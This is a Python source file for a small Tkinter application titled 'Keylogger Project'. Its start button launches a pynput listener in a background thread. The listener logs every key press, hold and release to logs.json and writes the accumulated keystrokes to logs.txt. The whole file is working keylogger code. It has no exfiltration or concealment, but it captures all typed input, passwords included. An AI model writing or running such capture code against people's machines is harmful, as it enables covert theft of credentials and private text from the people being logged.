import tkinter as tk
from tkinter import *
from pynput import keyboard
import json
import threading # Required to prevent the window from freezing

# --- Variables ---
key_list = []
x = False
key_strokes = ""

# --- Functions ---
def update_txt_file(key_data):
    with open("logs.txt", "w") as f:
        f.write(key_data)

def update_json_file(data):
    with open('logs.json', 'w') as f: # Simplified to 'w' for text
        json.dump(data, f)

def on_press(key):
    global x, key_list
    if not x:
        key_list.append({'Pressed': f'{key}'})
        x = True
    else:
        key_list.append({'Held': f'{key}'})
    update_json_file(key_list)

def on_release(key):
    global x, key_list, key_strokes
    key_list.append({'Released': f'{key}'})
    if x: x = False
    update_json_file(key_list)
    
    key_strokes += str(key)
    update_txt_file(key_strokes)

# --- The Button Function ---
def butaction():
    print("[+] Running Keylogger successfully!\n[!] Saving the key logs in 'logs.json'")
    
    # This nested function runs the listener
    def start_listening():
        with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
            listener.join()

    # Create a 'thread' so the GUI doesn't crash/freeze
    threading.Thread(target=start_listening, daemon=True).start()

# --- GUI Setup ---
root = tk.Tk()
root.geometry("400x400")
root.title("Keylogger Page")

# Creating the layout using .grid() as seen in your photo
Label(root, text=" ").grid(row=0, column=0)
Label(root, text=" ").grid(row=1, column=0)
Label(root, text=" ").grid(row=2, column=0)

# The Main Heading
Label(root, text="Keylogger Project", font='Verdana 11 bold').grid(row=3, column=2)

Label(root, text=" ").grid(row=4, column=0)
Label(root, text=" ").grid(row=5, column=0)

# The Start Button
Button(root, text="Start Keylogger", command=butaction).grid(row=6, column=2)

root.mainloop()
